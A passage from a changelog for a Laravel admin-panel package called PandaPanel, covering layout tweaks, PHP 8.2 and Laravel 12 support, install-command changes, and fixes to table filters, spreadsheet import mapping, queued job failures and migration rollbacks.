  120px of nothing above the first row. The page heading is `text-xl` rather than `text-2xl`, and
  the page rhythm is 16px. All of it buys rows on screen, which is what a dense screen is for.
- **The selection bar and the form's save row are sticky.** Selecting a row used to insert a block
  that pushed every row down, moving the checkbox out from under the pointer mid-selection; and on
  a long form, Save was a scroll away from wherever you were. Both are now pinned to the bottom of
  the viewport. This also required `overflow-x-clip` in place of `overflow-x-hidden` on the content
  wrapper: `hidden` on one axis computes the other to `auto`, which makes that element a scroll
  container and silently captures every `position: sticky` inside it. `StylingTest` guards it,
  because that failure is invisible.
- `DataTable` takes a `bordered` prop. True standalone — a relation table, a table widget — and
  false on the resource index, where the surface around it is already the frame.
- **PHP 8.2 is supported.** The floor was `^8.3` and nothing required it — no typed class
  constants, no `#[\Override]`, no 8.3 standard library. PHP 8.2 resolves through Laravel
  12, and CI runs that combination. Laravel 11 remains unsupported and cannot be
  supported: every 11.x release is flagged by unpatched security advisories and composer
  refuses to resolve against it.
- The CI matrix runs ten test jobs (PHP 8.2/8.3/8.4 × Laravel 12/13 × lowest/stable,
  less the combination Laravel 13 does not allow), and static analysis twice.
  `composer require` for the framework and for testbench are separate calls, because one
  call moved testbench out of `require-dev`.
- `panel:install` is end-to-end: it registers the scaffolded panel in `config/panda-panel.php`
  itself, checks the npm dependencies, the eighteen host modules, Vite and Inertia, and offers to
  create a user, and records `.panel-assets.json` so the next upgrade can tell an edit
  from a stale copy. It ends by naming what is left rather than by printing steps that
  always appeared.
- The guest redirect is registered by the service provider rather than being a manual
  `bootstrap/app.php` step, using the same `afterResolving(Kernel::class)` ordering that made the
  manual step necessary. `register_guest_redirect` turns it off for an application that sets its
  own.
- `PanelPlugin::publishes()` is on the contract rather than only on the `Plugin` base class, so
  `panel:publish` asks any plugin — including one shipped as its own package, which should
  implement the interface directly. `Plugin::in($panel)` reads a plugin's configuration back from
  a panel.
- `composer.json` declares what the package actually uses: `laravel/framework`,
  `inertiajs/inertia-laravel`, `laravel/fortify`, `symfony/finder`, `ext-zip`, and
  `src/Support/helpers.php` as an autoloaded file. `minimum-stability` is now `stable`.
- `config/panda-panel.php` describes this package. It previously configured a skeleton whose
  classes were never written.

### Fixed

- **Clearing a table filter now clears it.** The server's rule is that the request wins whenever it
  mentions a value — including saying it is empty — and that absence is the only case that falls
  back to the session. The client broke that contract by *deleting* keys when clearing, so
  "cleared" and "never mentioned" arrived as the same request and the session put the filter
  straight back. Clearing the last filter, the "Clear filters" button, and clearing the search box
  were all affected. The client now says `filters=` and `search=` out loud.
- **A filter default could never be cleared.** `resolvedFilters()` re-applied a default whenever the
  resolved map was empty, which is also what "the user just cleared everything" looks like. It now
  distinguishes an empty map from an unspoken one, so a default fills genuine silence and nothing
  else.
- **Import column mapping past column Z.** The mapping select was built with `chr(65 + $index)`
  over `range(0, 25)`: correct for exactly twenty-six columns, and unfixable by hand after that —
  a spreadsheet with thirty columns had its last four unmappable, and index 26 would have rendered
  as `[`. Positions are now real spreadsheet labels (A…Z, AA, AB…) up to two hundred columns, and
  the select is searchable. Heading matching was never bounded, so a wider file still maps
  automatically.
- **A queued import or export that throws no longer disappears.** Neither job had a `failed()`
  handler, so a failure left the uploaded file on the disk — a copy of customer data nothing would
  ever delete — and left the user watching a notification bell that would never ring. Both now
  clean up and report, with the exception's own message.
- **Import is never retried; export is retried three times.** Not a preference: an export only
  reads rows and writes a file, so a failed attempt has changed nothing, while an import that
  failed halfway has already written rows and there is no general way to know which. Retrying an
  import would turn one bad import into two.
- **Laravel 12 actually works.** `Password::defaults()->toPasswordRulesString()` is a
  Laravel 13 method, and three pages called it directly — so the login, register,
  reset-password and security settings screens were a 500 on Laravel 12, under a
  constraint that claimed to support it. `PandaPanel\Support\PasswordRules` uses the
  framework's method where it exists and reproduces its exact output from
  `appliedRules()` where it does not. The whole suite now passes on both majors, and
  static analysis runs at both ends of the range because each end is certain about the
  other in a way that is wrong.
- `examples/resources/views/app.blade.php` uses Inertia's Blade directives rather than
  its class components. Component resolution falls back to
  `Application::getNamespace()`, which reads `autoload.psr-4` — and this suite's
  application lives in `examples/app` under `autoload-dev`, so `view:cache` failed on
  Laravel 12 and cascaded into a dozen unrelated tests.
- The `notifications` migration's `down()` no longer drops a table the application owned. `up()`
  has always skipped a table it found, so `down()` and `dropIfExists()` were not symmetric and
  rolling this package back deleted an application's notifications. `PandaPanel\Support\PackageSchema`
  now establishes ownership — no other ran migration claims the name, and the columns are exactly
  the ones `up()` creates — and leaves the table standing whenever the answer is not a clear yes.
- Generators read the package's own stubs, falling back to the application's published copies.
  They previously read `base_path('stubs/panel')` only, so every `make:panel*` failed on a real
  install.
- `panel:icons` scans the framework's source as well as `app/`. It previously saw only the
  application's panels, so running it in an installed project stripped every built-in action's
  icon out of the registry.
- `panel:icons` no longer empties the registry when `@lucide/vue` is absent; with nothing to check
  names against, the declared names are taken as given.
- The `notifications` and `two_factor_email_confirmed_at` migrations check before they touch
  anything, and run from the package by default — a panel cannot render its first page without the
  notifications table.
- The unread count degrades to zero rather than 500ing when that table has not been migrated yet.
- The web middleware are appended to the `web` group as the HTTP kernel resolves, so
  `bootstrap/app.php` no longer silently overwrites them.
- Stub imports are ordered so generated code passes `pint --test`.
- `PanelManifest` writes through `bootstrapPath()` instead of `base_path('bootstrap/...')`, so an
  application that relocates that directory does not end up with a manifest `optimize:clear`
  cannot find.
- `docs/` and `.ai/rules/` name `PandaPanel\*` and `src/**` rather than the pre-extraction
  `App\Panel\*` and `app/Panel/**`.

### Removed

- `routes/web.php`, `resources/views/index.blade.php` and `resources/lang/`, all left over from a
  package skeleton and all referring to classes that did not exist.
- `integration/`, a copy of the application the framework was extracted from, still on the old
  `App\Panel\` namespace. `examples/` covers what it documented, and is executed by the suite.
- `docs/architecture.md`, the prompt the framework was generated from rather than documentation
  of it.
